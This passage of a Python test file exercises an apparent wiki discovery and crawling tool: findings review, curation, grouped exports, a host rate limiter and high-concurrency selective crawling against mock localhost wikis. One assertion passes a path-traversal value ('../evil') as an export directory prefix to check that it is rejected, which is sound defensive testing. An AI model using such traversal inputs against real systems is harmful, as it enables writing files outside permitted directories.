        wid_1, wid_2 = w1["id"], w2["id"]
        assert sum(wf["findings_count"] for wf in wiki_facets) == all_data["total_all"]

        # Filtering Review by wiki_id scopes findings and rule/family/severity facets while keeping wiki switcher complete
        w1_data = client.get("/api/review/findings", params={"wiki_id": wid_1, "limit": 200}).json()
        assert w1_data["total_matching"] == w1["findings_count"]
        assert {f["wiki_target_id"] for f in w1_data["findings"]} == {wid_1}
        assert sum(w1_data["facets"]["severities"].values()) == w1["findings_count"]
        assert sum(r["count"] for r in w1_data["facets"]["rules"]) == w1["findings_count"]
        assert sum(f["count"] for f in w1_data["facets"]["families"]) == w1["findings_count"]
        assert len(w1_data["facets"]["wikis"]) == 2

        w2_findings = client.get("/api/review/findings", params={"wiki_id": wid_2, "limit": 200}).json()["findings"]
        w1_pick_ids = [f["id"] for f in w1_data["findings"][:2]]
        w2_pick_ids = [w2_findings[0]["id"]]
        assert client.post("/api/results/items", json={"finding_ids": w1_pick_ids, "reviewer_note": "W1", "priority_tag": "high"}).status_code == 200
        assert client.post("/api/results/items", json={"finding_ids": w2_pick_ids, "reviewer_note": "W2", "priority_tag": "medium"}).status_code == 200

        refreshed_facets = {wf["id"]: wf for wf in client.get("/api/review/findings").json()["facets"]["wikis"]}
        assert refreshed_facets[wid_1]["curated_count"] == len(w1_pick_ids)
        assert refreshed_facets[wid_2]["curated_count"] == len(w2_pick_ids)

        # Results endpoint separates curated evidence into grouped wikis & filters by wiki_id
        res_data = client.get("/api/results").json()
        assert res_data["total"] == res_data["total_all"] == len(w1_pick_ids) + len(w2_pick_ids)
        assert len(res_data["wikis"]) == 2
        res_by_id = {g["wiki_target_id"]: g for g in res_data["wikis"]}
        assert res_by_id[wid_1]["curated_count"] == len(w1_pick_ids)
        assert res_by_id[wid_2]["curated_count"] == len(w2_pick_ids)

        res_w1 = client.get("/api/results", params={"wiki_id": wid_1}).json()
        assert res_w1["total"] == len(w1_pick_ids) and res_w1["total_all"] == len(w1_pick_ids) + len(w2_pick_ids)
        assert {item["wiki_target_id"] for item in res_w1["results"]} == {wid_1}

        # group_by="wiki" preview & single-wiki save scope
        r_prev_grouped = client.post(
            "/api/results/preview",
            json={"format": "json", "group_by": "wiki", "fields": ["wiki_url", "rule_id", "severity", "reviewer_note"]},
        )
        assert r_prev_grouped.status_code == 200
        grouped_payload = json.loads(r_prev_grouped.json()["content"])
        assert grouped_payload["grouped_by"] == "wiki"
        assert len(grouped_payload["wiki_summaries"]) == 2
        assert len(grouped_payload["grouped_results"]) == 2

        r_save_w1 = client.post(
            "/api/results/save",
            json={"format": "json", "wiki_id": wid_1, "group_by": "none", "fields": ["wiki_url", "rule_id"]},
        )
        assert r_save_w1.status_code == 200 and r_save_w1.json()["count"] == len(w1_pick_ids)
        assert Path(r_save_w1.json()["full_path"]).exists()

        assert client.post("/api/results/save-per-wiki", json={"format": "md", "directory_prefix": "../evil"}).status_code == 400
        r_pw = client.post(
            "/api/results/save-per-wiki",
            json={"format": "md", "fields": ["rule_id", "severity", "page_url", "reviewer_note"], "directory_prefix": "by_wiki_bundle"},
        )
        assert r_pw.status_code == 200
        pw_data = r_pw.json()
        assert pw_data["total_files"] == 2 and pw_data["total_findings"] == len(w1_pick_ids) + len(w2_pick_ids)
        assert len({f["relative_path"] for f in pw_data["files"]}) == 2
        for fmeta in pw_data["files"]:
            assert fmeta["relative_path"].startswith("by_wiki_bundle/")
            saved_p = Path(fmeta["full_path"])
            assert saved_p.exists()
            content = saved_p.read_text(encoding="utf-8")
            assert w1["candidate_url"] in content or w2["candidate_url"] in content

        assert client.post("/api/results/remove", json={"wiki_id": wid_1}).json()["curated_count"] == 1
        assert [g["wiki_target_id"] for g in client.get("/api/results").json()["wikis"]] == [wid_2]


def test_host_rate_limiter_lru_eviction() -> None:
    """Verify HostRateLimiter bounds memory across many distinct hosts."""
    limiter = HostRateLimiter(min_interval_sec=0.0, cooldown_sec=0.01, max_tracked_hosts=64)

    async def _run() -> None:
        for i in range(90):
            url = f"http://203.0.113.{(i % 200) + 1}:8{i:03d}/wiki" if i < 20 else f"http://host-{i}.example.org/wiki"
            async with limiter.slot(url):
                pass
            if i % 5 == 0:
                limiter.cooldown(url, delay_sec=0.0)

    asyncio.run(_run())
    assert len(limiter._states) <= 64


def test_selective_pass2_grouping_search_api_and_high_worker_controls(
    isolated_wiki_db,
    mock_wiki_network,
) -> None:
    """Verify GET /api/wikis?q=..., selective Pass 2 on imported targets, high workers (96), and Pass 2 UI controls."""
    with TestClient(create_app()) as client:
        bundle = Pass1HandoffBundle(
            pass1_job_id=88,
            total_targets=3,
            targets=[
                DiscoveredWikiTargetRecord(
                    source_pass1_job_id=88,
                    source_pass1_target_id=11,
                    ip_address="127.0.0.1",
                    port=mock_wiki_network["usemod_port"],
                    scheme="http",
                    candidate_url=f"http://127.0.0.1:{mock_wiki_network['usemod_port']}/wiki.cgi",
                    recent_changes_url=f"http://127.0.0.1:{mock_wiki_network['usemod_port']}/wiki.cgi?action=rc",
                    wiki_engine="usemod_prowiki",
                    wiki_confidence_score=0.95,
                    protocol_verdict="CONFIRMED_LIVE_WIKI",
                    page_title="DSEWiki",
                ),
                DiscoveredWikiTargetRecord(
                    source_pass1_job_id=88,
                    source_pass1_target_id=12,
                    ip_address="127.0.0.1",
                    port=mock_wiki_network["mediawiki_port"],
                    scheme="http",
                    candidate_url=f"http://127.0.0.1:{mock_wiki_network['mediawiki_port']}/",
                    wiki_engine="mediawiki",
                    wiki_confidence_score=0.95,
                    protocol_verdict="CONFIRMED_LIVE_WIKI",
                    page_title="PublicTestWiki",
                ),
                DiscoveredWikiTargetRecord(
                    source_pass1_job_id=88,
                    source_pass1_target_id=13,
                    ip_address="127.0.0.1",
                    port=mock_wiki_network["dokuwiki_port"],
                    scheme="http",
                    candidate_url=f"http://127.0.0.1:{mock_wiki_network['dokuwiki_port']}/doku.php",
                    wiki_engine="dokuwiki",
                    wiki_confidence_score=0.90,
                    protocol_verdict="CONFIRMED_LIVE_WIKI",
                    page_title="Internal Docs - DokuWiki",
                ),
            ],
        )
        assert client.post("/api/targets/import", json=bundle.model_dump(mode="json")).status_code == 200

        wikis = client.get("/api/wikis", params={"only_wikis": "true"}).json()["wikis"]
        assert len(wikis) == 3

        r_q = client.get("/api/wikis", params={"only_wikis": "true", "q": "Internal Docs"})
        assert len(r_q.json()["wikis"]) == 1 and r_q.json()["wikis"][0]["wiki_engine"] == "dokuwiki"

        by_engine = {w["wiki_engine"]: w for w in wikis}
        selected_ids = [by_engine["usemod_prowiki"]["id"], by_engine["dokuwiki"]["id"]]
        skipped_id = by_engine["mediawiki"]["id"]

        r_p2 = client.post(
            "/api/pass2/crawl",
            json={
                "name": "Selective High-Worker Pass 2",
                "wiki_target_ids": selected_ids,
                "pass2_workers": 96,
                "browser_engine": "httpx",
                "max_pages_per_wiki": 10,
                "max_depth": 2,
                "sync": True,
            },
        )
        assert r_p2.status_code == 200
        assert r_p2.json()["concurrency"] == 96
        assert {w["id"] for w in r_p2.json()["wikis"]} == set(selected_ids)

        after_by_id = {w["id"]: w for w in client.get("/api/wikis", params={"only_wikis": "true"}).json()["wikis"]}
        assert after_by_id[selected_ids[0]]["pass2_status"] == "completed"
        assert after_by_id[selected_ids[1]]["pass2_status"] == "completed"
        assert after_by_id[skipped_id]["pass2_status"] == "not_started"
        assert after_by_id[skipped_id]["ai_verdict"] == "unverified"

        html = client.get("/").text
        for expected_id in (
            "btnCrawlSelected",
            "btnSelectUnverifiedWikis",
            "btnSelectAllVisibleWikis",
            "btnClearSelectedWikis",
            "chkSelectAllWikisHeader",
            "groupWikisBy",
            "filterWikiSearch",
            "tablePass2Workers",
            "cfgPass2Concurrency",
        ):
            assert f'id="{expected_id}"' in html

    runner = CliRunner()
    h_p2 = runner.invoke(cli_app, ["crawl", "--help"], env={"COLUMNS": "200"})
    assert h_p2.exit_code == 0
    for flag in ("--pass2-workers", "--workers", "--concurrency", "--from-pass1-db", "--from-pass1-api"):
        assert flag in h_p2.output
